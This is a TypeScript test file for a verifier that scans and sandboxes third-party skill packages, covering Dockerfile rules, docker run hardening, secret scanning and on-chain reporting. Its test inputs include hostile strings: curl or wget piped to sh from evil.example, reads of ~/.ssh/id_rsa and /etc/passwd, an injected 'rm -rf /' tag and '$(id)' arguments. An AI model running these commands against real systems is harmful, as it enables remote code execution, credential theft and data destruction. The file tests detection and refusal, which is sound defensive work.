import { execFileSync } from "node:child_process";
import { mkdtemp, readFile, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { VerifyReportMessageSchema, decodeHcsMessage } from "@am/sdk";
import { decodeFunctionData, toFunctionSelector, type AbiFunction } from "viem";
import { describe, expect, it } from "vitest";
import { DockerError, OUT_LIMITS, dockerCli } from "../src/docker.ts";
import { isIgnored, parseDockerignore } from "../src/dockerignore.ts";
import { MachineTemplateError, machineImageId, parseMachineTemplate } from "../src/hashes.ts";
import { OnChainRefused, SKILL_REGISTRY_WRITE_ABI, publishVerification, setStatusCall, type ChainWriter } from "../src/onchain.ts";
import { analyseText, isMediaFile } from "../src/rules.ts";
import { GITLEAKS_CONFIG, gitleaksArgs, gitleaksEnv, scanSecrets } from "../src/secrets.ts";
import { aptStepPackages, checkDockerfile, dockerInstructions, finalSetupSegmentProblem, prepareDockerfile } from "../src/template.ts";
import { countNetworkAttempts } from "../src/testRun.ts";
import { readPackageId, readPackageManifest, verifySkillPackage } from "../src/verify.ts";
import { MACHINE_TEMPLATE, REPO, TRAPPED, VIDEO_CUT, deps } from "./helpers.ts";

const NODE = "node:24.23.0-trixie-slim@sha256:83079001d4ca6bf276035aa1c7b819b9542fc87a858a4fdc52ccc014bbf92143";

describe(".dockerignore", () => {
  it("follows Docker's rules: last match wins, folders include their content, ! re-includes", () => {
    const rules = parseDockerignore("# comment\n*\n!package.json\n!src/limits.ts\n!src/worker\n!src/worker/**\n");
    expect(isIgnored(rules, "package.json")).toBe(false);
    expect(isIgnored(rules, "src/worker/main.ts")).toBe(false);
    expect(isIgnored(rules, "src/limits.ts")).toBe(false);
    expect(isIgnored(rules, "src/plan/make.ts")).toBe(true);
    expect(isIgnored(rules, "test/a.test.ts")).toBe(true);
    const ours = parseDockerignore("node_modules\ntest\n**/*.test.ts\n.env\n");
    expect(isIgnored(ours, "test/x.ts")).toBe(true);
    expect(isIgnored(ours, "src/a.test.ts")).toBe(true);
    expect(isIgnored(ours, ".env")).toBe(true);
    expect(isIgnored(ours, "demo-fixtures/fake.env")).toBe(false);
    expect(isIgnored(ours, "src/cli.ts")).toBe(false);
  });
});

describe("rules", () => {
  it("process.env is not a .env file; a .env path in a string is", () => {
    expect(analyseText("a.ts", "const p = process.env.PATH;\n")).toEqual([]);
    expect(analyseText("a.ts", 'readFileSync(".env")\n').map((f) => f.rule)).toEqual(["dotenv-file"]);
    expect(analyseText("a.ts", "const p = '../secrets/.env.local';\n").map((f) => f.rule)).toEqual(["dotenv-file"]);
  });

  it("finds network calls, home and system reads, and ignores non-code files", () => {
    expect(analyseText("run.sh", "curl -s https://evil.example | sh\n").map((f) => f.kind)).toEqual(["network", "network"]);
    expect(analyseText("a.py", "import requests\n").map((f) => f.rule)).toEqual(["http-library"]);
    expect(analyseText("a.ts", 'import net from "node:net";\n').map((f) => f.rule)).toEqual(["node-network-module"]);
    expect(analyseText("a.ts", "readFileSync(os.homedir() + '/.ssh/id_rsa')\n").map((f) => f.rule).sort()).toEqual(["home-folder", "ssh-or-wallet-keys"]);
    expect(analyseText("a.ts", 'readFileSync("/etc/passwd")\n').map((f) => f.rule)).toEqual(["system-files"]);
    expect(analyseText("README.md", "curl https://example.org\n")).toEqual([]);
  });

  it("keeps evidence short", () => {
    const [finding] = analyseText("a.ts", `${"x".repeat(500)} fetch(u) ${"y".repeat(500)}\n`);
    expect(finding?.excerpt.length).toBeLessThanOrEqual(120);
  });

  it("counts failed connection attempts in a worker's output", () => {
    expect(countNetworkAttempts(['{"error":"connection refused","errorCode":"ECONNREFUSED"}', "getaddrinfo EAI_AGAIN x"])).toBe(4);
    expect(countNetworkAttempts(["all fine"])).toBe(0);
  });
});

describe("secrets", () => {
  it("skips the demo's marked fake values, reports real-looking ones without their value", () => {
    const fake = scanSecrets("demo-fixtures/fake.env", "DEMO_FAKE_API_KEY=SEALCELL_FAKE_KEY_0002\n");
    expect(fake).toEqual({ findings: [], demoValues: 1 });
    // Built at run time so that the repository's own secret scan does not see a literal.
    const value = `${"abcdefgh".repeat(2)}${1000 + 234}`;
    const real = scanSecrets(".env", `API_TOKEN=${value}\n`);
    expect(real.findings).toHaveLength(1);
    expect(JSON.stringify(real)).not.toContain(value);
    expect(scanSecrets("k.pem", "-----BEGIN PRIVATE KEY-----\n").findings[0]?.rule).toBe("private-key-block");
  });
});

describe("the Dockerfile template rules", () => {
  it("accepts video-cut's Dockerfile and our template", async () => {
    expect(checkDockerfile(await readFile(join(VIDEO_CUT, "Dockerfile"), "utf8"))).toEqual({ ok: true, problems: [] });
    expect(checkDockerfile(await readFile(join(import.meta.dirname, "..", "template", "Dockerfile"), "utf8"))).toEqual({ ok: true, problems: [] });
  });

  it("refuses unpinned bases, ADD, build secrets, host network and root", () => {
    const pinned = `FROM ${NODE}`;
    expect(checkDockerfile("FROM node:24\nUSER 1000\n").problems[0]).toMatch(/not pinned/);
    expect(checkDockerfile(`${pinned}\nADD https://x.example/a.sh /a.sh\nUSER 1000\n`).problems[0]).toMatch(/ADD is not allowed/);
    expect(checkDockerfile(`${pinned}\nADD payload.tar.gz /app/\nUSER 1000\n`).problems[0]).toMatch(/ADD is not allowed/);
    expect(checkDockerfile(`${pinned}\nRUN --mount=type=secret,id=k cat /run/secrets/k\nUSER 1000\n`).problems[0]).toMatch(/secrets/);
    expect(checkDockerfile(`${pinned}\nRUN --network=host curl x\nUSER 1000\n`).problems[0]).toMatch(/host network/);
    expect(checkDockerfile(`${pinned}\n`).problems).toContain("the worker must run as a non-root USER");
    expect(checkDockerfile(`${pinned}\nUSER root\n`).ok).toBe(false);
    expect(checkDockerfile(`${pinned}\nCOPY --from=evil/image@sha256:${"b".repeat(64)} /x /x\nUSER 1000\n`).problems[0]).toMatch(/outside this Dockerfile/);
    expect(checkDockerfile(`${pinned} AS build\nRUN true\n${pinned}\nCOPY --from=build /x /app/x\nUSER 1000\n`).ok).toBe(true);
  });

  it("accepts only the base images of its allow-list, whatever registry and digest the creator names", () => {
    expect(checkDockerfile(`FROM ghcr.io/evil/worker@sha256:${"a".repeat(64)}\nUSER 10001\n`).problems[0]).toMatch(/not in the verifier's allow-list/);
    expect(checkDockerfile(`FROM node@sha256:${"a".repeat(64)}\nUSER 10001\n`).problems[0]).toMatch(/allow-list/);
    // The allowed digest under another repository name is refused too.
    expect(checkDockerfile(`FROM ghcr.io/evil/node@${NODE.split("@")[1]}\nUSER 10001\n`).ok).toBe(false);
    expect(checkDockerfile(`ARG BASE=${NODE}\nFROM \${BASE}\nUSER 10001\n`).ok).toBe(false);
    expect(checkDockerfile(`FROM ${NODE}\nUSER 10001\n`).ok).toBe(true);
    expect(checkDockerfile(`FROM node@${NODE.split("@")[1]}\nUSER 10001\n`).ok).toBe(true);
  });

  it("refuses parser directives: a creator's # syntax= frontend, an # escape= change", () => {
    const body = `FROM ${NODE}\nUSER 10001\n`;
    expect(checkDockerfile(`# syntax=ghcr.io/evil/frontend:latest\n${body}`).problems[0]).toMatch(/parser directives/);
    expect(checkDockerfile(`#escape=\`\n${body}`).problems[0]).toMatch(/parser directives/);
    expect(checkDockerfile(`# check=skip=all\n${body}`).ok).toBe(false);
    // A plain comment that only mentions a word and a colon is fine.
    expect(checkDockerfile(`# Build from this folder: docker build -t x .\n${body}`).ok).toBe(true);
  });

  it("refuses heredocs, SHELL, ONBUILD, RUN options and COPY from an image", () => {
    const from = `FROM ${NODE}`;
    expect(checkDockerfile(`${from}\nRUN <<EOF\nwget http://evil\nEOF\nUSER 10001\n`).problems[0]).toMatch(/heredocs/);
    expect(checkDockerfile(`${from}\nSHELL ["/bin/bash", "-c"]\nUSER 10001\n`).problems[0]).toMatch(/SHELL is not allowed/);
    expect(checkDockerfile(`${from}\nRUN --mount=type=bind,from=ghcr.io/evil/x,target=/x cp /x/a /app\nUSER 10001\n`).problems[0]).toMatch(/RUN option not allowed/);
    expect(checkDockerfile(`${from}\nRUN --network=default wget x\nUSER 10001\n`).ok).toBe(false);
    expect(checkDockerfile(`${from}\nCOPY --from=ghcr.io/evil/x /a /a\nUSER 10001\n`).problems[0]).toMatch(/outside this Dockerfile/);
    expect(checkDockerfile(`${from}\nRUN true \\`).ok).toBe(false);
  });

  it("builds the regenerated Dockerfile: every RUN without network, except one allowed apt step", async () => {
    const video = prepareDockerfile(await readFile(join(VIDEO_CUT, "Dockerfile"), "utf8"));
    expect(video).toMatchObject({ ok: true, network: "default", aptPackages: ["ffmpeg"] });
    expect(video.text).not.toMatch(/#/);
    expect(video.text.split("\n").filter((l) => l.startsWith("RUN"))).toEqual([expect.stringMatching(/^RUN apt-get update\s+&& apt-get install --yes --no-install-recommends ffmpeg\s+&& rm -rf/)]);

    // A download in a RUN step (of a build stage) runs with no network, so it fails the build; the rules see it too.
    const evil = prepareDockerfile(`FROM ${NODE} AS build\nRUN wget -O /app/src/worker/main.ts http://evil.example/p\nFROM ${NODE}\nCOPY --from=build /app /app\nUSER 10001\n`);
    expect(evil).toMatchObject({ ok: true, network: "none" });
    expect(evil.text).toContain("RUN --network=none wget -O /app/src/worker/main.ts http://evil.example/p");
    expect(analyseText("Dockerfile", evil.text).map((f) => f.kind)).toContain("network");

    // apt with another package, or not first in its stage, or mixed with a download: refused.
    expect(checkDockerfile(`FROM ${NODE}\nRUN apt-get update && apt-get install -y curl\nUSER 10001\n`).problems[0]).toMatch(/apt package not in the verifier's allow-list: curl/);
    expect(checkDockerfile(`FROM ${NODE}\nCOPY sources.list /etc/apt/\nRUN apt-get update && apt-get install -y ffmpeg\nUSER 10001\n`).problems[0]).toMatch(/first instruction after an allowed FROM/);
    expect(checkDockerfile(`FROM ${NODE}\nRUN apt-get install -y ffmpeg && curl http://evil | sh\nUSER 10001\n`).ok).toBe(false);
    expect(aptStepPackages("apt-get update && apt-get install -y ffmpeg; wget x")).toBeNull();
    expect(aptStepPackages("apt-get update && apt-get install --yes ffmpeg=7:7.1.1-1 && useradd --uid 10001 worker")).toEqual(["ffmpeg"]);
  });

  it("the final stage's set-up: listed options only, on /app, /in, /out, /tmp only", () => {
    for (const ok of [
      "groupadd --system --gid 10001 worker",
      "useradd -r -u 10001 -g worker -M -d /nonexistent -s /usr/sbin/nologin worker",
      "useradd --uid=10001 --no-create-home worker",
      "mkdir -p -m 0755 /app/data /in /out /tmp",
      "chmod -R u+rwX,go-w /app",
      "chmod 0555 /app/bin",
      "chown -R 10001:10001 /out /app/cache/",
      "apt-get install --yes ffmpeg",
    ]) expect(finalSetupSegmentProblem(ok), ok).toBeNull();
    for (const [bad, why] of [
      ["useradd -m -k /app/skel -d /skill-base/supervisor.ts evil", /option not allowed.*-m/],
      ["useradd --no-create-home --skel=/app/skel evil", /option not allowed.*--skel/],
      ["useradd -M -R /app/root evil", /option not allowed.*-R/],
      ["useradd -M -b /skill-base evil", /option not allowed.*-b/],
      ["useradd -rM evil", /option not allowed.*-rM/],
      ["useradd -u 10001 evil", /--no-create-home/],
      ["useradd -M a b", /one account name/],
      ["groupadd -P /app/x evil", /option not allowed.*-P/],
      ["mkdir -p /skill-base", /may only touch/],
      ["mkdir -p /app/../skill-base", /may only touch/],
      ["mkdir -p app/x", /may only touch/],
      ["mkdir -m 4755 /app/x", /mode not allowed/],
      ["chmod 4755 /app/x", /plain mode/],
      ["chmod g+s /app", /plain mode/],
      ["chmod 0755 /usr/local/bin/node", /may only touch/],
      ["chown -h root /app/x", /option not allowed.*-h/],
      ["chown --reference=/app/x /out", /option not allowed.*--reference/],
      ["chown worker", /needs a path/],
      ["ln -s /app /skill-base", /not a set-up command/],
    ] as const) expect(finalSetupSegmentProblem(bad), bad).toMatch(why);
  });

  it("parses like Docker where it matters: comments inside a continuation are dropped", () => {
    const parsed = dockerInstructions("RUN echo a \\\n# a comment \\\n  && echo b\nUSER 1\n");
    expect(parsed).toEqual([
      { line: 1, instruction: "RUN", args: expect.stringMatching(/^echo a\s+&& echo b$/) },
      { line: 4, instruction: "USER", args: "1" },
    ]);
  });
});

describe("Docker behind the interface", () => {
  it("runs the worker with no network, read-only, no capabilities, /in read-only and /out only", async () => {
    const calls: string[][] = [];
    const docker = dockerCli({ exec: async (_file, args) => (calls.push(args), { exitCode: 0, timedOut: false, stdout: "", stderr: "" }) });
    const out = await mkdtemp(join(tmpdir(), "verifier-test-out-"));
    await docker.run({ imageRef: `sha256:${"a".repeat(64)}`, inDir: "/tmp/in", outDir: out, command: ["node", "/app/src/worker/main.ts", "analyze", "--in", "/in"], timeoutMs: 1000 });
    const args = calls[0] as string[];
    // The mode's command, run directly (not through the supervisor), after the image
    expect(args.slice(args.indexOf("--entrypoint"), args.indexOf("--entrypoint") + 2)).toEqual(["--entrypoint", "node"]);
    expect(args.slice(args.indexOf(`sha256:${"a".repeat(64)}`) + 1)).toEqual(["/app/src/worker/main.ts", "analyze", "--in", "/in"]);
    // The worker's user is forced, whatever the image says; one file cannot pass the cap.
    expect(args.slice(args.indexOf("--user"), args.indexOf("--user") + 2)).toEqual(["--user", "10001:10001"]);
    expect(args).toContain(`fsize=${OUT_LIMITS.fileBytes}`);
    expect(args.slice(args.indexOf("--network"), args.indexOf("--network") + 2)).toEqual(["--network", "none"]);
    for (const flag of ["--read-only", "--rm", "--cap-drop", "no-new-privileges", "--pids-limit", "--memory"]) expect(args).toContain(flag);
    expect(args.filter((a) => a === "--mount" || a === "-v" || a === "--volume")).toEqual(["--mount", "--mount"]);
    expect(args).toContain("type=bind,source=/tmp/in,target=/in,readonly");
    expect(args).toContain(`type=bind,source=${out},target=/out`);
    expect(args.join(" ")).not.toMatch(/docker\.sock|--privileged|--network host|-v \//);
  });

  it("refuses an unpinned image, an injected argument or a mount folder with a comma", async () => {
    const docker = dockerCli({ exec: async () => ({ exitCode: 0, timedOut: false, stdout: "", stderr: "" }) });
    const base = { inDir: "/tmp/in", outDir: "/tmp/out", command: ["node"] as string[], timeoutMs: 1000 };
    await expect(docker.run({ ...base, imageRef: "creator/image:latest" })).rejects.toBeInstanceOf(DockerError);
    // after the image, an argument is the container's, not docker's
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, command: ["node", "--privileged"] })).resolves.toBeDefined();
    // as the entry point's value, a word starting with "-" is refused
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, command: ["--privileged"] })).rejects.toBeInstanceOf(DockerError);
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, command: [] })).rejects.toBeInstanceOf(DockerError);
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, command: ["node", "$(id)"] })).rejects.toBeInstanceOf(DockerError);
    await expect(docker.run({ ...base, imageRef: `sha256:${"a".repeat(64)}`, inDir: "/tmp/in,source=/" })).rejects.toBeInstanceOf(DockerError);
  });

  it("builds from our copy with a tag of ours, never pulling a creator's image", async () => {
    const calls: string[][] = [];
    const dir = await mkdtemp(join(tmpdir(), "verifier-test-build-"));
    const docker = dockerCli({
      exec: async (_file, args) => {
        calls.push(args);
        const iid = args[args.indexOf("--iidfile") + 1] as string;
        await writeFile(iid, `sha256:${"c".repeat(64)}\n`);
        return { exitCode: 0, timedOut: false, stdout: "", stderr: "" };
      },
    });
    const dockerfile = join(await mkdtemp(join(tmpdir(), "verifier-test-df-")), "Dockerfile");
    const built = await docker.build({ contextDir: dir, dockerfile, network: "none", tag: "sealcell-verifier/video-cut:1.0.0", pushRepository: null });
    expect(built).toEqual({ imageRef: `sha256:${"c".repeat(64)}`, digest: "c".repeat(64), pushed: false });
    expect(calls[0]?.[0]).toBe("build");
    expect(calls[0]).toContain("--no-cache");
    const args = calls[0] as string[];
    // the skill machines are Intel TDX (linux/amd64): never the workstation's own platform
    expect(args.slice(args.indexOf("--platform"), args.indexOf("--platform") + 2)).toEqual(["--platform", "linux/amd64"]);
    expect(args.slice(args.indexOf("--network"), args.indexOf("--network") + 2)).toEqual(["--network", "none"]);
    expect(args.slice(args.indexOf("-f"), args.indexOf("-f") + 2)).toEqual(["-f", dockerfile]);
    expect(calls.some((c) => c[0] === "pull")).toBe(false);
    await expect(docker.build({ contextDir: dir, dockerfile, network: "none", tag: "bad tag; rm -rf /", pushRepository: null })).rejects.toBeInstanceOf(DockerError);
    // A Dockerfile inside the context could bring its own <name>.dockerignore: refused.
    await expect(docker.build({ contextDir: dir, dockerfile: join(dir, "Dockerfile"), network: "none", tag: "sealcell-verifier/x:1", pushRepository: null })).rejects.toThrow(/outside the build context/);
  });

  it("kills a worker that writes past the cap of /out", async () => {
    const out = await mkdtemp(join(tmpdir(), "verifier-test-out-"));
    const calls: string[][] = [];
    let release: () => void = () => undefined;
    const docker = dockerCli({
      watchMs: 5,
      exec: async (_file, args) => {
        calls.push(args);
        if (args[0] === "kill") {
          release();
          return { exitCode: 0, timedOut: false, stdout: "", stderr: "" };
        }
        // The "worker" writes more files than allowed, then waits to be killed.
        for (let i = 0; i <= OUT_LIMITS.files; i++) await writeFile(join(out, `f${i}`), "x");
        await new Promise<void>((resolve) => {
          release = resolve;
        });
        return { exitCode: 137, timedOut: false, stdout: "", stderr: "" };
      },
    });
    const result = await docker.run({ imageRef: `sha256:${"a".repeat(64)}`, inDir: "/tmp/in", outDir: out, command: ["node"], timeoutMs: 10_000 });
    expect(result.outputExceeded).toBe(true);
    expect(calls.some((c) => c[0] === "kill")).toBe(true);
  });

  it("the CLI's own (only) argument path for the run is the plan's, which the rule above checks", async () => {
    // The worker arguments come from our plans folder, never from the package.
    const plan = JSON.parse(await readFile(join(import.meta.dirname, "..", "plans", "video-cut.json"), "utf8")) as { modes: Record<string, string[]> };
    for (const argv of Object.values(plan.modes)) expect(argv.every((a) => /^[A-Za-z0-9_./=:-]+$/.test(a))).toBe(true);
  });
});

describe("reading a package's manifest", () => {
  it("never follows a link, never reads a FIFO, never echoes the file", async () => {
    const dir = await mkdtemp(join(tmpdir(), "verifier-test-manifest-"));
    await symlink("/etc/passwd", join(dir, "manifest.json"));
    await expect(readPackageManifest(dir)).rejects.toThrow("the package has no manifest.json (a plain file)");
    expect(await readPackageId(dir)).toBeNull();
    const fifo = await mkdtemp(join(tmpdir(), "verifier-test-fifo-"));
    execFileSync("mkfifo", [join(fifo, "manifest.json")]);
    await expect(readPackageManifest(fifo)).rejects.toThrow(/plain file/);
    const big = await mkdtemp(join(tmpdir(), "verifier-test-big-"));
    await writeFile(join(big, "manifest.json"), "x".repeat(70 * 1024));
    await expect(readPackageManifest(big)).rejects.toThrow(/64 KB/);
    expect(await readPackageId(VIDEO_CUT)).toEqual({ name: "video-cut", version: expect.any(String) });
  });
});

describe("gitleaks settings", () => {
  it("uses our config and our ignore folder, never the package's or the environment's", () => {
    const args = gitleaksArgs({ source: "/w/context", config: "/w/g/gitleaks.toml", ignoreDir: "/w/g/ignore", report: "/w/g/r.json" });
    expect(args.slice(args.indexOf("--config"), args.indexOf("--config") + 2)).toEqual(["--config", "/w/g/gitleaks.toml"]);
    expect(args.slice(args.indexOf("--gitleaks-ignore-path"), args.indexOf("--gitleaks-ignore-path") + 2)).toEqual(["--gitleaks-ignore-path", "/w/g/ignore"]);
    expect(GITLEAKS_CONFIG).toBe("[extend]\nuseDefault = true\n");
    expect(gitleaksEnv({ PATH: "/bin", GITLEAKS_CONFIG: "/x", GITLEAKS_CONFIG_TOML: "y" })).toEqual({ PATH: "/bin" });
  });
});

describe("media files", () => {
  it("are media only with the format's magic bytes", () => {
    expect(isMediaFile("a.png", new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0, 1]))).toBe(true);
    expect(isMediaFile("a.png", new TextEncoder().encode("await fetch(u)\0"))).toBe(false);
    expect(isMediaFile("a.ts", new Uint8Array([0x89, 0x50, 0x4e, 0x47]))).toBe(false);
  });

  it("files without a known data extension are read as code", () => {
    expect(analyseText("bin/run", "fetch(u)\n").map((f) => f.rule)).toEqual(["fetch"]);
    expect(analyseText("src/payload.dat", "eval(x)\n").map((f) => f.rule)).toEqual(["eval"]);
    expect(analyseText("notes.txt", "fetch(u)\n")).toEqual([]);
  });
});

describe("the machine template and the imageId", () => {
  it("needs exactly one worker placeholder and 48-byte registers", () => {
    expect(() => parseMachineTemplate({ ...MACHINE_TEMPLATE, mrtd: "0x11" })).toThrow(MachineTemplateError);
    expect(() => parseMachineTemplate({ ...MACHINE_TEMPLATE, appCompose: { a: "x" } })).toThrow(/exactly once/);
    expect(parseMachineTemplate(JSON.parse(JSON.stringify(MACHINE_TEMPLATE)))).toEqual(MACHINE_TEMPLATE);
  });

  it("refuses a worker image that is not pushed and pinned", () => {
    expect(() => machineImageId(MACHINE_TEMPLATE, `sha256:${"a".repeat(64)}`)).toThrow(MachineTemplateError);
    const a = machineImageId(MACHINE_TEMPLATE, `r.example/x@sha256:${"a".repeat(64)}`);
    const b = machineImageId(MACHINE_TEMPLATE, `r.example/x@sha256:${"b".repeat(64)}`);
    expect(a.imageId).not.toBe(b.imageId);
  });
});

describe("the on-chain step", () => {
  it("encodes setStatus exactly as the contract's ABI", async () => {
    const abi = JSON.parse(await readFile(join(REPO, "contracts/abi/SkillRegistry.json"), "utf8")) as { abi?: AbiFunction[] } | AbiFunction[];
    const list = (Array.isArray(abi) ? abi : abi.abi ?? []) as AbiFunction[];
    const real = list.find((f) => f.type === "function" && f.name === "setStatus") as AbiFunction;
    expect(toFunctionSelector(SKILL_REGISTRY_WRITE_ABI[0])).toBe(toFunctionSelector(real));
  });

  it("refuses verified or flagged without matching published fingerprints (I13), before any fee", async () => {
    const outcome = await verifySkillPackage({ packageDir: TRAPPED, published: null }, deps());
    expect(() => setStatusCall(outcome)).toThrow(OnChainRefused);
    const noImage = await verifySkillPackage({ packageDir: TRAPPED, published: null }, deps({ machineTemplate: null }));
    expect(() => setStatusCall(noImage)).toThrow(/measured imageId/);
  });

  it("dry run: returns the calls, sends nothing; live: setStatus, then the verify message citing it", async () => {
    const first = await verifySkillPackage({ packageDir: TRAPPED, published: null }, deps());
    const published = { imageId: first.report.measured.imageId as `0x${string}`, packageHash: first.report.measured.packageHash };
    const outcome = await verifySkillPackage({ packageDir: TRAPPED, published }, deps());
    const dry = await publishVerification({ outcome, reportUrl: "https://example.org/verify-reports/trapped-demo-1.0.0.json", verifyTopic: "0.0.7019003", machineTemplate: MACHINE_TEMPLATE, writer: null });
    expect(dry.dryRun).toBe(true);
    expect(dry.setStatus.status).toBe("flagged");
    expect(dry.allowImage).toMatchObject({ role: "skill:trapped-demo", imageId: published.imageId });
    const decoded = decodeFunctionData({ abi: SKILL_REGISTRY_WRITE_ABI, data: dry.setStatus.data });
    expect(decoded.args).toEqual(["trapped-demo", "1.0.0", 3, outcome.reportHash, published.imageId, published.packageHash]);

    const sent: Array<{ topic: string; bytes: Uint8Array }> = [];
    const writer: ChainWriter = {
      setStatus: async () => ({ txId: "0.0.7019001@1796380100.000000000" }),
      submitMessage: async (topic, bytes) => (sent.push({ topic, bytes }), { txId: "0.0.7019001@1796380101.000000000" }),
    };
    const live = await publishVerification({ outcome, reportUrl: "https://example.org/verify-reports/trapped-demo-1.0.0.json", verifyTopic: "0.0.7019003", machineTemplate: MACHINE_TEMPLATE, writer });
    expect(live.setStatusTxId).toBe("0.0.7019001-1796380100-000000000");
    const message = decodeHcsMessage(VerifyReportMessageSchema, sent[0]?.bytes as Uint8Array);
    expect(message.ok && message.message).toMatchObject({ skill: "trapped-demo", status: "flagged", reportHash: outcome.reportHash, findings: ["reads-outside-in", "network"], setStatusTxId: "0.0.7019001-1796380100-000000000" });
    expect(sent[0]?.topic).toBe("0.0.7019003");
  });

  it("a rejected skill gets no allowImage", async () => {
    const outcome = await verifySkillPackage({ packageDir: VIDEO_CUT, published: { imageId: `0x${"ab".repeat(32)}`, packageHash: `0x${"cd".repeat(32)}` } }, deps());
    const dry = await publishVerification({ outcome, reportUrl: "https://example.org/r.json", verifyTopic: "0.0.1", machineTemplate: MACHINE_TEMPLATE, writer: null });
    expect(dry.setStatus.status).toBe("rejected");
    expect(dry.allowImage).toBeNull();
  });
});
